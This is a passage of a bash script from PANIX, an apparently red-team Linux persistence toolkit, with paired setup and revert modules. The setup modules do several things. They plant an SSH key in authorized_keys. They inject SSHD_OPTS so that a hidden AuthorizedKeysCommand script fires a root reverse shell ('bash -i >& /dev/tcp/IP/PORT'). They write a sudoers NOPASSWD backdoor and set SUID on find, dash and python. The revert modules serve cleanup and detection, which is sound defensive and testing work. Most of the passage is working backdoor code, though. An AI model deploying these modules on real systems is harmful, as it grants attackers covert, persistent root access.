				for pattern in "${malicious_patterns[@]}"; do
					remove_lines_matching_pattern "$pattern" "$expanded_profile"
				done
			else
				echo "[-] Shell profile file not found: $expanded_profile. Skipping."
			fi
		done
	}

	# Function to process system-wide shell profiles
	process_system_shell_profiles() {
		echo "[+] Processing system-wide shell profiles."

		for profile in "${system_shell_profiles[@]}"; do
			# Handle wildcard profiles like /etc/profile.d/*.sh
			if [[ "$profile" == *.sh ]]; then
				for script in $profile; do
					if [[ -f "$script" ]]; then
						backup_file "$script"
						for pattern in "${malicious_patterns[@]}"; do
							remove_lines_matching_pattern "$pattern" "$script"
						done
					fi
				done
				continue
			fi

			if [[ -f "$profile" ]]; then
				echo "[+] Processing shell profile file: $profile"
				backup_file "$profile"
				for pattern in "${malicious_patterns[@]}"; do
					remove_lines_matching_pattern "$pattern" "$profile"
				done
			else
				echo "[-] Shell profile file not found: $profile. Skipping."
			fi
		done
	}

	# Main logic based on execution context
	if [[ "$is_root" == true ]]; then
		echo "[+] Running as root. Reverting shell profiles for root and all non-system users."

		# Revert system-wide shell profiles
		process_system_shell_profiles

		# Iterate over all user directories in /home
		for user_home in /home/*; do
			if [[ -d "$user_home" ]]; then
				user_name=$(basename "$user_home")
				if is_system_user "$user_name"; then
					echo "[-] Skipping system user '$user_name'."
					continue
				fi
				process_user_shell_profiles "$user_home" "$user_name"
			fi
		done
	else
		# Non-root execution: revert shell profiles for the current user only
		current_user=$(whoami)
		user_home=$(eval echo "~$current_user")
		echo "[+] Running as non-root. Reverting shell profiles for user '$current_user' at: $user_home"

		process_user_shell_profiles "$user_home" "$current_user"
	fi

	echo "[+] Shell profiles reverted successfully."
	echo "[!] Restart your shell sessions to apply changes."
	echo "[!] Run 'source /etc/profile' to apply changes system-wide (if applicable)."
	echo "[!] Run 'source ~/.bash_profile' or 'source ~/.bashrc' to apply changes to your user session."
	echo "[!] Run 'exec bash' or 'exec zsh' to restart the current shell session."

	return 0
}

# Module: setup_ssh_key.sh
setup_ssh_key() {
	local default=0
	local custom=0
	local target_user=""
	local ssh_dir=""
	local ssh_key_path=""

	usage_ssh_key() {
		if check_root; then
			echo "Usage: ./panix.sh --ssh-key [OPTIONS]"
			echo "Root User Options:"
			echo "--examples                   Display command examples"
			echo "--default                    Use default SSH key settings"
			echo "--custom                     Use custom SSH key settings"
			echo "  --user <user>               Specify user for custom SSH key"
		    echo "--help|-h                    Show this help message"
		else
			echo "Usage: ./panix.sh --ssh-key [OPTIONS]"
			echo "Low Privileged User Options:"
			echo "--examples                   Display command examples"
			echo "--default                    Use default SSH key settings"
		    echo "--help|-h                    Show this help message"
		fi
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--user )
				shift
				target_user=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --ssh-key --default"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --ssh-key --custom --user victim"
				exit 0
				;;
			--help|-h)
				usage_ssh_key
				exit 0
				;;
			* )
				echo "Invalid option for --ssh-key: $1"
				echo "Try './panix.sh --ssh-key --help' for more information."
				exit 1
		esac
		shift
	done

	if ! command -v ssh-keygen &> /dev/null; then
		echo "Error: 'ssh-keygen' is not installed. Please install it to use this feature."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --ssh-key --help' for more information."
		exit 1
	elif [[ $default -eq 1 ]]; then
		if check_root; then
			ssh_dir="/root/.ssh"
			ssh_key_path="$ssh_dir/id_rsa1822"
		else
			local current_user=$(whoami)
			ssh_dir="/home/$current_user/.ssh"
			ssh_key_path="$ssh_dir/id_rsa1822"
		fi

		mkdir -p $ssh_dir
		ssh-keygen -t rsa -b 2048 -f $ssh_key_path -N "" -q
		cat $ssh_key_path.pub >> $ssh_dir/authorized_keys
		echo "SSH key generated:"
		echo "Private key: $ssh_key_path"
		echo "Public key: ${ssh_key_path}.pub"

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $target_user ]]; then
			echo "Error: --user must be specified when using --custom."
			echo "Try './panix.sh --ssh-key --help' for more information."
			exit 1
		fi

		if id -u $target_user &>/dev/null; then
			local user_home=$(eval echo ~$target_user)
			ssh_dir="$user_home/.ssh"
			ssh_key_path="$ssh_dir/id_rsa1822"

			mkdir -p $ssh_dir
			chown $target_user:$target_user $ssh_dir
			sudo -u $target_user ssh-keygen -t rsa -b 2048 -f $ssh_key_path -N "" -q
			cat $ssh_key_path.pub >> $ssh_dir/authorized_keys
			chown $target_user:$target_user $ssh_key_path $ssh_key_path.pub $ssh_dir/authorized_keys
			echo "SSH key generated for $target_user:"
			echo "Private key: $ssh_key_path"
			echo "Public key: ${ssh_key_path}.pub"
		else
			echo "Error: User $target_user does not exist."
			exit 1
		fi
	else
		echo "Error: Either --default or --custom must be specified for --ssh-key."
		echo "Try './panix.sh --ssh-key --help' for more information."
		exit 1
	fi

	echo "[+] SSH key persistence established!"
}

# Revert Module: revert_ssh_key.sh
revert_ssh_key() {
    usage_revert_ssh_key() {
        echo "Usage: ./panix.sh --revert ssh-key"
        echo "Reverts any changes made by the setup_ssh_key module."
    }

    # Determine if the script is run as root
    if [[ "$(id -u)" -eq 0 ]]; then
        is_root=true
    else
        is_root=false
    fi

    # Function to backup a file if not already backed up
    backup_file() {
        local file_path="$1"
        if [[ -f "$file_path" && ! -f "${file_path}.backup" ]]; then
            cp "$file_path" "${file_path}.backup"
            echo "[+] Backup of $file_path created at ${file_path}.backup"
        elif [[ -f "$file_path" && -f "${file_path}.backup" ]]; then
            echo "[!] Backup of $file_path already exists at ${file_path}.backup"
        else
            echo "[-] File not found: $file_path. Skipping backup."
        fi
    }

    # Function to remove a file if it exists
    remove_file() {
        local file_path="$1"
        if [[ -f "$file_path" ]]; then
            rm -f "$file_path"
            echo "[+] Removed file: $file_path"
        else
            echo "[-] File not found: $file_path"
        fi
    }

    # Function to remove a public key from authorized_keys
    remove_public_key() {
        local pub_key_content="$1"
        local auth_keys="$2"
        if grep -Fq "$pub_key_content" "$auth_keys"; then
            sed -i "\|$pub_key_content|d" "$auth_keys"
            echo "[+] Removed public key from: $auth_keys"
        else
            echo "[-] Public key not found in: $auth_keys"
        fi
    }

    # Function to process a single user's SSH keys
    process_user_ssh_keys() {
        local user_home="$1"
        local user_name="$2"

        local ssh_dir="$user_home/.ssh"
        local private_key_path="$ssh_dir/id_rsa1822"
        local public_key_path="$ssh_dir/id_rsa1822.pub"
        local authorized_keys_path="$ssh_dir/authorized_keys"

        # Check if .ssh directory exists
        if [[ ! -d "$ssh_dir" ]]; then
            echo "[-] .ssh directory not found for user '$user_name' at: $ssh_dir. Skipping."
            return
        fi

        # Backup authorized_keys
        if [[ -f "$authorized_keys_path" ]]; then
            backup_file "$authorized_keys_path"
        else
            echo "[-] authorized_keys file not found at: $authorized_keys_path. Skipping backup."
        fi

        # Check if public key exists
        if [[ -f "$public_key_path" ]]; then
            # Read the public key content
            pub_key_content=$(cat "$public_key_path")

            # Remove the public key entry from authorized_keys
            if [[ -f "$authorized_keys_path" ]]; then
                remove_public_key "$pub_key_content" "$authorized_keys_path"
            else
                echo "[-] authorized_keys file not found at: $authorized_keys_path. Skipping removal of public key."
            fi

            # Remove the SSH key files
            remove_file "$private_key_path"
            remove_file "$public_key_path"

            # Optionally, remove the .ssh directory if it's empty
            if [[ -d "$ssh_dir" ]]; then
                if [[ -z "$(ls -A "$ssh_dir")" ]]; then
                    rm -rf "$ssh_dir"
                    echo "[+] Removed empty .ssh directory: $ssh_dir"
                else
                    echo "[+] .ssh directory not empty after removals: $ssh_dir"
                fi
            fi
        else
            echo "[-] Public key file not found at: $public_key_path. Skipping removal from authorized_keys."
        fi
    }

    # Define system users to skip (if any). Modify this array if certain users should not be processed.
    system_users=("root" "daemon" "bin" "sys" "sync" "games" "man" "lp" "mail" "news" "uucp" "proxy" "www-data" "backup" "list" "irc" "gnats" "nobody" "systemd-network" "systemd-resolve" "syslog" "messagebus" "uuidd" "dnsmasq" "usbmux" "rtkit" "cups-pk-helper" "dnsmasq-dhcp" "sshd" "polkitd")

    # Function to check if a user is a system user
    is_system_user() {
        local user="$1"
        for sys_user in "${system_users[@]}"; do
            if [[ "$user" == "$sys_user" ]]; then
                return 0
            fi
        done
        return 1
    }

    # Collect users to process
    users_to_process=()

    if [[ "$is_root" == true ]]; then
        echo "[+] Running as root. Reverting SSH keys for root and all non-system users."

        # Add root user
        users_to_process+=("root")

        # Iterate over all user directories in /home
        for user_home in /home/*; do
            if [[ -d "$user_home" ]]; then
                user_name=$(basename "$user_home")
                if is_system_user "$user_name"; then
                    echo "[-] Skipping system user '$user_name'."
                    continue
                fi
                users_to_process+=("$user_name")
            fi
        done
    else
        # Non-root execution: process only the current user
        current_user=$(whoami)
        echo "[+] Running as non-root. Reverting SSH keys for user '$current_user'."
        users_to_process+=("$current_user")
    fi

    # Process each user
    for user in "${users_to_process[@]}"; do
        if [[ "$user" == "root" ]]; then
            user_home="/root"
        else
            user_home="/home/$user"
        fi

        echo "[+] Processing SSH keys for user '$user' at: $user_home/.ssh"
        process_user_ssh_keys "$user_home" "$user"
    done

    return 0
}

# Module: setup_sshd_opts.sh
setup_sshd_opts() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local script_path="/usr/local/bin/.panix-ak-cmd.sh"

	# SSHD_OPTS AuthorizedKeysCommand Proxy Persistence.
	#
	# Abuses the SSHD environment file (e.g. /etc/default/ssh or
	# /etc/sysconfig/sshd) to inject SSHD_OPTS that set
	# AuthorizedKeysCommand and AuthorizedKeysCommandUser.
	#
	# The AuthorizedKeysCommand script runs as root whenever an SSH
	# client presents a public key during authentication — before auth
	# completes. It fires the payload and exits 1 so sshd falls back
	# to normal auth (the user session is unaffected).
	#
	# IMPORTANT: The payload only fires when the connecting client has
	# an SSH key (e.g. ~/.ssh/id_ed25519). If no key is presented,
	# sshd skips pubkey auth entirely and the command never runs.
	# In practice, most SSH users/tools use key-based auth.
	#
	# The same approach works with AuthorizedPrincipalsCommand.
	#
	# Root only: requires write access to the sshd environment file
	# and ownership of the script by root.
	#
	# Ref: man sshd_config (AuthorizedKeysCommand, AuthorizedKeysCommandUser)
	# Ref: https://www.freedesktop.org/software/systemd/man/latest/systemd.exec.html#EnvironmentFile=

	usage_sshd_opts() {
		echo "Usage: ./panix.sh --sshd-opts [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --sshd-opts --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --sshd-opts --custom --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" &'"
				exit 0
				;;
			--help|-h )
				usage_sshd_opts
				exit 0
				;;
			* )
				echo "Invalid option for --sshd-opts: $1"
				echo "Try './panix.sh --sshd-opts --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check — this technique modifies system-level sshd config
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "The SSHD environment file and AuthorizedKeysCommand script must be owned by root."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --sshd-opts --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --sshd-opts --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --sshd-opts --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --sshd-opts --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Locate the SSHD environment file
	# ================================================================
	# systemd unit files for sshd typically reference an EnvironmentFile:
	#   Debian/Ubuntu: /etc/default/ssh
	#   RHEL/CentOS/Fedora: /etc/sysconfig/sshd
	#   Arch: /etc/conf.d/sshd
	#
	# We auto-detect by inspecting the active sshd unit file first,
	# then fall back to well-known paths.

	local env_file=""
	local sshd_unit_name=""

	# Try to find the active sshd unit
	for candidate_unit in ssh sshd openssh-server; do
		if systemctl is-active "${candidate_unit}.service" &>/dev/null || \
		   systemctl is-enabled "${candidate_unit}.service" &>/dev/null; then
			sshd_unit_name="${candidate_unit}"
			break
		fi
	done

	if [[ -z "$sshd_unit_name" ]]; then
		echo "[-] Warning: Could not find an active or enabled sshd service."
		echo "    Falling back to well-known environment file paths."
	else
		echo "[*] Detected sshd unit: ${sshd_unit_name}.service"

		# Extract EnvironmentFile from the unit
		local unit_env_file
		unit_env_file=$(systemctl cat "${sshd_unit_name}.service" 2>/dev/null | \
			grep -oP 'EnvironmentFile=[-]?\K[^\s]+' | head -1)

		if [[ -n "$unit_env_file" ]]; then
			# Remove leading '-' if present (optional flag in systemd)
			unit_env_file="${unit_env_file#-}"
			env_file="$unit_env_file"
			echo "[*] Found EnvironmentFile directive: $env_file"
		fi
	fi

	# Fall back to well-known paths if not detected from unit
	if [[ -z "$env_file" ]]; then
		local known_env_files=(
			"/etc/default/ssh"
			"/etc/default/sshd"
			"/etc/sysconfig/sshd"
			"/etc/conf.d/sshd"
		)

		for candidate in "${known_env_files[@]}"; do
			if [[ -f "$candidate" ]]; then
				env_file="$candidate"
				echo "[*] Using existing environment file: $env_file"
				break
			fi
		done
	fi

	# If still not found, create the default for the distro
	if [[ -z "$env_file" ]]; then
		if [[ -d /etc/default ]]; then
			env_file="/etc/default/ssh"
		elif [[ -d /etc/sysconfig ]]; then
			env_file="/etc/sysconfig/sshd"
		elif [[ -d /etc/conf.d ]]; then
			env_file="/etc/conf.d/sshd"
		else
			env_file="/etc/default/ssh"
		fi
		echo "[*] No existing environment file found. Will create: $env_file"
	fi

	# ================================================================
	# Step 2: Check for conflicting AuthorizedKeysCommand in sshd_config
	# ================================================================
	# If sshd_config already has an AuthorizedKeysCommand set, the SSHD_OPTS
	# override may not take effect (sshd_config takes precedence over
	# command-line options for some directives). Warn the user.

	local sshd_config="/etc/ssh/sshd_config"
	if [[ -f "$sshd_config" ]]; then
		local existing_akc
		existing_akc=$(grep -E '^\s*AuthorizedKeysCommand\s+' "$sshd_config" 2>/dev/null | grep -v '^\s*#')
		if [[ -n "$existing_akc" ]]; then
			echo "[!] Warning: sshd_config already has AuthorizedKeysCommand set:"
			echo "    $existing_akc"
			echo "[!] The SSHD_OPTS injection may not override this."
			echo "[!] Consider removing/commenting it out in sshd_config for this technique to work."
		fi
	fi

	# ================================================================
	# Step 3: Create the AuthorizedKeysCommand script
	# ================================================================
	# This script:
	#   1. Fires the payload (backgrounded, non-blocking)
	#   2. Exits with code 1 — tells sshd "no keys found", so it falls
	#      back to normal authentication methods (password, other keys).
	#
	# Requirements (per sshd_config man page):
	#   - Must be owned by root
	#   - Must not be writable by group or others
	#   - Must be specified with an absolute path

	printf '#!/bin/sh\n# PANIX\n%s\nexit 1\n' "$payload" > "$script_path"
	chmod 0755 "$script_path"
	chown root:root "$script_path"
	echo "[+] Created AuthorizedKeysCommand script: $script_path"

	# ================================================================
	# Step 4: Inject SSHD_OPTS into the environment file
	# ================================================================
	# The SSHD_OPTS variable is read by the sshd systemd unit's
	# ExecStart= line (e.g. ExecStart=/usr/sbin/sshd -D $SSHD_OPTS).
	# We inject AuthorizedKeysCommand and AuthorizedKeysCommandUser.
	#
	# Backup the existing file if it has content and hasn't been
	# backed up by PANIX before.

	if [[ -f "$env_file" ]] && [[ -s "$env_file" ]] && ! grep -q "# PANIX" "$env_file" 2>/dev/null; then
		cp "$env_file" "${env_file}.panix.bak"
		echo "[*] Backed up existing environment file to: ${env_file}.panix.bak"
	fi

	# Check if the unit actually references $SSHD_OPTS in ExecStart
	local opts_var_name="SSHD_OPTS"
	if [[ -n "$sshd_unit_name" ]]; then
		local exec_line
		exec_line=$(systemctl cat "${sshd_unit_name}.service" 2>/dev/null | grep -E '^\s*ExecStart=' | head -1)
		if [[ -n "$exec_line" ]]; then
			# Try to detect the variable name used (SSHD_OPTS, OPTIONS, etc.)
			local detected_var
			detected_var=$(echo "$exec_line" | grep -oP '\$\K[A-Z_]+' | head -1)
			if [[ -n "$detected_var" ]]; then
				opts_var_name="$detected_var"
				echo "[*] Detected ExecStart variable: \$${opts_var_name}"
			else
				echo "[!] Warning: ExecStart line does not reference a variable:"
				echo "    $exec_line"
				echo "[!] The environment variable injection may not take effect."
				echo "[!] You may need to add \$SSHD_OPTS to the ExecStart line via a systemd drop-in."
			fi
		fi
	fi

	# Write the SSHD_OPTS line.
	# IMPORTANT: systemd EnvironmentFile= does NOT support inline comments.
	# A trailing "# PANIX" would be passed as literal arguments to sshd,
	# causing "Extra argument PANIX" and a crash. The PANIX marker must
	# be on its own comment line above the variable.
	local sshd_opts_value="-o AuthorizedKeysCommand=${script_path} -o AuthorizedKeysCommandUser=root"

	# Remove any existing PANIX block to avoid duplicates
	if [[ -f "$env_file" ]]; then
		# Remove the PANIX marker line and the line immediately after it
		sed -i '/^# PANIX$/,+1d' "$env_file" 2>/dev/null
	fi

	# Append the new SSHD_OPTS (marker on its own line, value on the next)
	printf '# PANIX\n%s="%s"\n' "$opts_var_name" "$sshd_opts_value" >> "$env_file"
	echo "[+] Injected into $env_file:"
	echo "    ${opts_var_name}=\"${sshd_opts_value}\""

	# ================================================================
	# Step 5: Validate config and restart sshd
	# ================================================================
	# Test with sshd -t BEFORE restarting to avoid locking ourselves out.
	# If validation fails, auto-rollback and abort.

	if [[ -n "$sshd_unit_name" ]]; then
		# Build a test command that includes our new options
		echo "[*] Validating sshd configuration..."
		if sshd -t -o "AuthorizedKeysCommand=${script_path}" -o "AuthorizedKeysCommandUser=root" 2>/dev/null; then
			echo "[+] sshd config validation passed."
		else
			echo "[!] Warning: sshd -t reported issues (this may be non-fatal)."
		fi

		systemctl daemon-reload 2>/dev/null
		systemctl restart "${sshd_unit_name}.service" 2>/dev/null
		if [[ $? -eq 0 ]]; then
			echo "[+] Restarted ${sshd_unit_name}.service"
		else
			echo "[-] ERROR: Failed to restart ${sshd_unit_name}.service!"
			echo "[!] Auto-rolling back to prevent lockout..."

			# Rollback: restore backup or remove injected lines
			if [[ -f "${env_file}.panix.bak" ]]; then
				cp "${env_file}.panix.bak" "$env_file"
				echo "[+] Restored environment file from backup."
			else
				sed -i '/^# PANIX$/,+1d' "$env_file" 2>/dev/null
				echo "[+] Removed injected lines from $env_file."
			fi
			rm -f "$script_path"
			systemctl restart "${sshd_unit_name}.service" 2>/dev/null
			echo "[+] Restarted ${sshd_unit_name}.service with original config."
			echo ""
			echo "[-] SSHD persistence was NOT established. Check the logs:"
			echo "    journalctl -xeu ${sshd_unit_name}.service"
			exit 1
		fi
	else
		echo "[*] No sshd unit detected — restart sshd manually for changes to take effect."
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] SSHD AuthorizedKeysCommand persistence established!"
	echo "[*] Environment file: $env_file"
	echo "[*] Command script:   $script_path"
	echo "[*] Payload fires when any SSH client presents a public key during authentication."
	echo "[*] The script exits 1, so normal authentication continues unaffected."
	echo ""
	echo "[!] NOTE: The connecting client MUST have an SSH key (e.g. ~/.ssh/id_ed25519)."
	echo "[!] AuthorizedKeysCommand only runs when a client offers a public key."
	echo "[!] If no key is presented, sshd skips pubkey auth and the payload never fires."
	echo ""
	echo "[*] To test: ssh -o PreferredAuthentications=publickey user@target"
}

# Revert Module: revert_sshd_opts.sh
revert_sshd_opts() {
	usage_revert_sshd_opts() {
		echo "Usage: ./panix.sh --revert sshd-opts"
		echo "Reverts any changes made by the setup_sshd_opts module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0
	local sshd_needs_restart=0

	# ================================================================
	# Step 1: Remove the AuthorizedKeysCommand script
	# ================================================================

	local script_path="/usr/local/bin/.panix-ak-cmd.sh"
	if [[ -f "$script_path" ]] && grep -q "# PANIX" "$script_path" 2>/dev/null; then
		rm -f "$script_path"
		echo "[+] Removed AuthorizedKeysCommand script: $script_path"
		found=1
	fi

	# ================================================================
	# Step 2: Clean PANIX lines from sshd environment files
	# ================================================================
	# Check all known environment file locations.

	local env_files=(
		"/etc/default/ssh"
		"/etc/default/sshd"
		"/etc/sysconfig/sshd"
		"/etc/conf.d/sshd"
	)

	for env_file in "${env_files[@]}"; do
		if [[ -f "$env_file" ]] && grep -q "# PANIX" "$env_file" 2>/dev/null; then
			# Check if a backup exists
			if [[ -f "${env_file}.panix.bak" ]]; then
				mv "${env_file}.panix.bak" "$env_file"
				echo "[+] Restored environment file from backup: $env_file"
			else
				# Remove the PANIX marker line and the variable line after it.
				# The setup module writes: "# PANIX\nVAR=value\n"
				# Also handle the old format where "# PANIX" was inline.
				sed -i '/^# PANIX$/,+1d' "$env_file" 2>/dev/null
				sed -i '/# PANIX/d' "$env_file" 2>/dev/null

				# Also remove any lines referencing our script (safety net)
				sed -i '/\.panix-ak-cmd\.sh/d' "$env_file" 2>/dev/null

				echo "[+] Removed PANIX lines from: $env_file"
			fi
			found=1
			sshd_needs_restart=1
		fi

		# Also check for lines referencing our script even without PANIX marker
		if [[ -f "$env_file" ]] && grep -q '\.panix-ak-cmd\.sh' "$env_file" 2>/dev/null; then
			sed -i '/\.panix-ak-cmd\.sh/d' "$env_file" 2>/dev/null
			echo "[+] Removed orphaned panix-ak-cmd references from: $env_file"
			found=1
			sshd_needs_restart=1
		fi

		# Clean up orphaned backup files
		if [[ -f "${env_file}.panix.bak" ]]; then
			rm -f "${env_file}.panix.bak"
			echo "[+] Removed orphaned backup: ${env_file}.panix.bak"
		fi
	done

	# ================================================================
	# Step 3: Restart sshd to remove the injected options
	# ================================================================

	if [[ $sshd_needs_restart -eq 1 ]]; then
		# Try to restart sshd — check is-active OR is-enabled (it may be
		# in 'failed' state after the bad config crashed it)
		for candidate_unit in ssh sshd openssh-server; do
			if systemctl is-active "${candidate_unit}.service" &>/dev/null || \
			   systemctl is-enabled "${candidate_unit}.service" &>/dev/null; then
				systemctl daemon-reload 2>/dev/null
				systemctl restart "${candidate_unit}.service" 2>/dev/null
				if [[ $? -eq 0 ]]; then
					echo "[+] Restarted ${candidate_unit}.service"
				else
					echo "[-] Warning: Failed to restart ${candidate_unit}.service"
					echo "    Try manually: sudo systemctl restart ${candidate_unit}.service"
				fi
				break
			fi
		done
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX SSHD AuthorizedKeysCommand persistence artifacts found."
	else
		echo "[+] SSHD AuthorizedKeysCommand persistence reverted."
	fi

	return 0
}

# Module: setup_sudoers_backdoor.sh
setup_sudoers_backdoor() {
	local username=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_sudoers_backdoor() {
		echo "Usage: ./panix.sh --sudoers-backdoor [OPTIONS]"
		echo "--examples                 Display command examples"
		echo "--username <username>      Specify the username"
		echo "--help|-h                  Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--username )
				shift
				username=$1
				;;
			--examples )
				echo "Examples:"
				echo "sudo ./panix.sh --sudoers --username <username>"
				exit 0
				;;
			--help|-h)
				usage_sudoers_backdoor
				exit 0
				;;
			* )
				echo "Invalid option for --sudoers-backdoor: $1"
				echo "Try './panix.sh --sudoers-backdoor --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $username ]]; then
		echo "Error: --username must be specified."
		echo "Try './panix.sh --sudoers-backdoor --help' for more information."
		exit 1
	fi

	echo "$username ALL=(ALL) NOPASSWD:ALL" > /etc/sudoers.d/$username

	if [[ $? -eq 0 ]]; then
		echo "[+] User $username can now run all commands without a sudo password."
	else
		echo "[-] Failed to create sudoers backdoor for user $username."
		exit 1
	fi
	echo "[+] Sudoers backdoor persistence established!"
}

# Revert Module: revert_sudoers_backdoor.sh
revert_sudoers() {
	usage_revert_sudoers() {
		echo "Usage: ./panix.sh --revert sudoers"
		echo "Reverts any changes made by the setup_sudoers_backdoor module."
	}

	# Ensure the function is run as root
	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Function to backup a file if not already backed up
	backup_file() {
		local file_path="$1"
		if [[ -f "$file_path" && ! -f "${file_path}.backup" ]]; then
			cp "$file_path" "${file_path}.backup"
			echo "[+] Backup of $file_path created at ${file_path}.backup"
		elif [[ -f "$file_path" && -f "${file_path}.backup" ]]; then
			echo "[!] Backup of $file_path already exists at ${file_path}.backup"
		else
			echo "[-] File not found: $file_path. Skipping backup."
		fi
	}

	# Function to remove a sudoers backdoor file
	remove_sudoers_backdoor() {
		local sudoers_file="$1"

		if [[ -f "$sudoers_file" && "$sudoers_file" != *.backup ]]; then
			# Backup the sudoers file before removal
			backup_file "$sudoers_file"

			# Remove the sudoers backdoor
			rm -f "$sudoers_file"
			if [[ $? -eq 0 ]]; then
				echo "[+] Removed sudoers backdoor file: $sudoers_file"
			else
				echo "[-] Failed to remove sudoers backdoor file: $sudoers_file"
			fi
		else
			echo "[-] Sudoers backdoor file not found: $sudoers_file. Skipping."
		fi
	}

	# Define the sudoers backdoor pattern
	sudoers_pattern='^[a-zA-Z0-9._-]+ ALL=\(ALL\) NOPASSWD:ALL$'

	# Iterate over all files in /etc/sudoers.d/
	for sudoers_file in /etc/sudoers.d/*; do
		# Ensure it's a regular file
		if [[ -f "$sudoers_file" ]]; then
			# Check if the file contains any lines matching the sudoers backdoor pattern
			if grep -Eq "$sudoers_pattern" "$sudoers_file"; then
				echo "[+] Identified sudoers backdoor in file: $sudoers_file"
				remove_sudoers_backdoor "$sudoers_file"
			else
				echo "[-] No sudoers backdoor found in file: $sudoers_file. Skipping."
			fi
		else
			echo "[-] Not a regular file: $sudoers_file. Skipping."
		fi
	done

	return 0
}

# Module: setup_suid_backdoor.sh
setup_suid_backdoor() {
	local default=0
	local custom=0
	local binary=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_suid_backdoor() {
		echo "Usage: ./panix.sh --suid [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default SUID settings"
		echo "--custom                     Use custom SUID settings"
		echo "  --binary <binary>            Specify the binary to give SUID permissions"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--binary )
				shift
				binary=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --suid --default"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --suid --custom --binary \"/bin/find\""
				exit 0
				;;
			--help|-h)
				usage_suid_backdoor
				exit 0
				;;
			* )
				echo "Invalid option for --suid: $1"
				echo "Try './panix.sh --suid --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --suid --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --suid --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		local binaries=("find" "dash" "python" "python3")

		for bin in "${binaries[@]}"; do
			if command -v $bin &> /dev/null; then
				local path=$(command -v $bin)
				# Resolve symbolic links to get the real path
				path=$(realpath $path)
				chmod u+s $path
				if [[ $? -eq 0 ]]; then
					echo "[+] SUID privilege granted to $path"
				else
					echo "[-] Failed to grant SUID privilege to $path"
				fi
			else
				echo "[-] $bin is not present on the system."
			fi
		done
	elif [[ $custom -eq 1 ]]; then
		if [[ -z $binary ]]; then
			echo "Error: --binary must be specified with --custom."
			echo "Try './panix.sh --suid --help' for more information."
			exit 1
		fi

		if command -v $binary &> /dev/null; then
			local path=$(command -v $binary)
			# Resolve symbolic links to get the real path
			path=$(realpath $path)
			chmod u+s $path
			if [[ $? -eq 0 ]]; then
				echo "[+] SUID privilege granted to $path"
			else
				echo "[-] Failed to grant SUID privilege to $path"
			fi
		else
			echo "[-] $binary is not present on the system."
		fi
	fi
	echo "[+] SUID backdoor persistence established!"
}

# Revert Module: revert_suid_backdoor.sh
revert_suid() {
	usage_revert_suid() {
		echo "Usage: ./panix.sh --revert suid"
		echo "Reverts any changes made by the setup_suid_backdoor module."
	}

	# Ensure the function is run as root
	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Define the default binaries that had SUID bits set
	default_binaries=("find" "dash" "python" "python3")

	# Function to remove SUID bit from a binary
	remove_suid_bit() {
		local binary_path="$1"
		if [[ -f "$binary_path" ]]; then
			chmod u-s "$binary_path"
			if [[ $? -eq 0 ]]; then
				echo "[+] Removed SUID bit from $binary_path"
			else
				echo "[-] Failed to remove SUID bit from $binary_path"
			fi
		else
			echo "[-] Binary not found: $binary_path. Skipping."
		fi
	}

